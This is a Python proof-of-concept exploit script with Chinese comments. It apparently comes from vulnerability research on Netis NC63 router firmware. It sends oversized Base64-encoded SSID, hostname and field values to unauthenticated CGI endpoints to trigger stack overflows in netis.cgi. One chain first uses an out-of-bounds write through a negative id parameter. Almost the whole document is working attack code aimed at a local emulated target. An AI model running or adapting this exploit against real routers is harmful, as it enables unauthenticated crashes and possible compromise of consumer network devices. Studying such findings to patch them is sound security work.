#!/usr/bin/env python3
# FIND-0009 PoC — Netis NC63 V3.0.0.3327 Base64 编码器 FUN_00402f84 无输出上限 → 栈溢出
# CWE-121 · 未认证 · 链 1：写超长 SSID → GET app=wlanInfo 触发站点 A(68B 栈缓冲)
#                    链 3：局域网长主机名 → GET app=arpList 触发站点 B(64B 栈缓冲)
#
# 用法:
#   python3 poc_find0009_encoder_overflow.py chain1 [ssid_len]   # 默认 250
#   python3 poc_find0009_encoder_overflow.py chain3
#   python3 poc_find0009_encoder_overflow.py siteC [field_b64_len]
#
# 预期（链 1）:
#   step1 skk_set.cgi 返回 ["SUCCESS"] 且 app=root 中 SSID 变长
#   step2 GET app=wlanInfo 后 netis.cgi 崩溃（serial.log: epc/BadVA/do_exit code:11），
#         溢出量 ≈ 4/3*ssid_len - 68 字节
import base64
import socket
import sys

HOST = "127.0.0.1"
PORT = 19080


def req(method, path, body=None, timeout=25):
    r = f"{method} /cgi-bin/{path} HTTP/1.0\r\nHost: {HOST}\r\n"
    if body is not None:
        r += "Content-Type: application/x-www-form-urlencoded\r\n"
        r += f"Content-Length: {len(body)}\r\n"
    r += "\r\n"
    s = socket.create_connection((HOST, PORT), timeout=timeout)
    s.sendall(r.encode() + (body or b""))
    out = b""
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
            out += c
    except socket.timeout:
        pass
    s.close()
    return out


def chain1(ssid_len=250):
    ssid = b"S" * ssid_len
    body = (b"wl_base_set=1&wl_idx=0&wlanMode=20&rp_ssid=" +
            base64.b64encode(ssid))
    print(f"[1] 写入 {ssid_len}B SSID（Base64 {len(base64.b64encode(ssid))}B）")
    print("    resp:", req("POST", "skk_set.cgi", body)[:120])
    print("[2] 触发站点 A（wlanInfo → FUN_00408c7c，目标 auStack_50[68]）")
    r = req("GET", "skk_get.cgi?app=wlanInfo")
    print("    resp:", r[:200])
    print(f"    预计编码输出 = {4*((ssid_len+2)//3)}B，溢出 {4*((ssid_len+2)//3)-68}B")


def chain3():
    print("[*] 链 3 需要局域网前置：伪造 DHCP 客户端并发送 >=48 字节主机名（option 12）")
    print("    例如 dnsmasq 租约行：<expiry> <mac> <ip> <48+字符主机名> <clientid>")
    print("[*] 随后触发（未认证）：")
    r = req("GET", "skk_get.cgi?app=arpList")
    print("    arpList resp:", r[:200])
    r = req("POST", "skk_set.cgi", b"dhcpRsvdIpList=keep_all")
    print("    dhcpRsvdIpList resp:", r[:200])


def siteC(n=200):
    # 通过 FIND-0006 的 id 越界写把超长字符串写进 type-0x10 字段位置，
    # 再用 app=root 触发站点 C（local_190[256]）。
    raw = b"A" * n + b"\x00"
    while len(raw) % 3:
        raw += b"Z"
    b64 = base64.b64encode(raw).decode()
    print(f"[1] 经 macFilterList id=-181 写入 {n}B 到 username/password 区域")
    body = f"macFilterList=mod&id=-181&comment={b64}".encode()
    print("    resp:", req("POST", "skk_set.cgi", body)[:120])
    print("[2] 触发站点 C（app=root → FUN_0040c144 case 0x10，目标 local_190[256]）")
    r = req("GET", "skk_get.cgi?app=root")
    print("    resp(前 200B):", r[:200])
    print(f"    预计编码输出 = {4*((n+2)//3)}B，溢出 {max(0, 4*((n+2)//3)-256)}B")


if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "chain1"
    if mode == "chain1":
        chain1(int(sys.argv[2]) if len(sys.argv) > 2 else 250)
    elif mode == "chain3":
        chain3()
    elif mode == "siteC":
        siteC(int(sys.argv[2]) if len(sys.argv) > 2 else 200)
    else:
        raise SystemExit("mode: chain1 | chain3 | siteC")
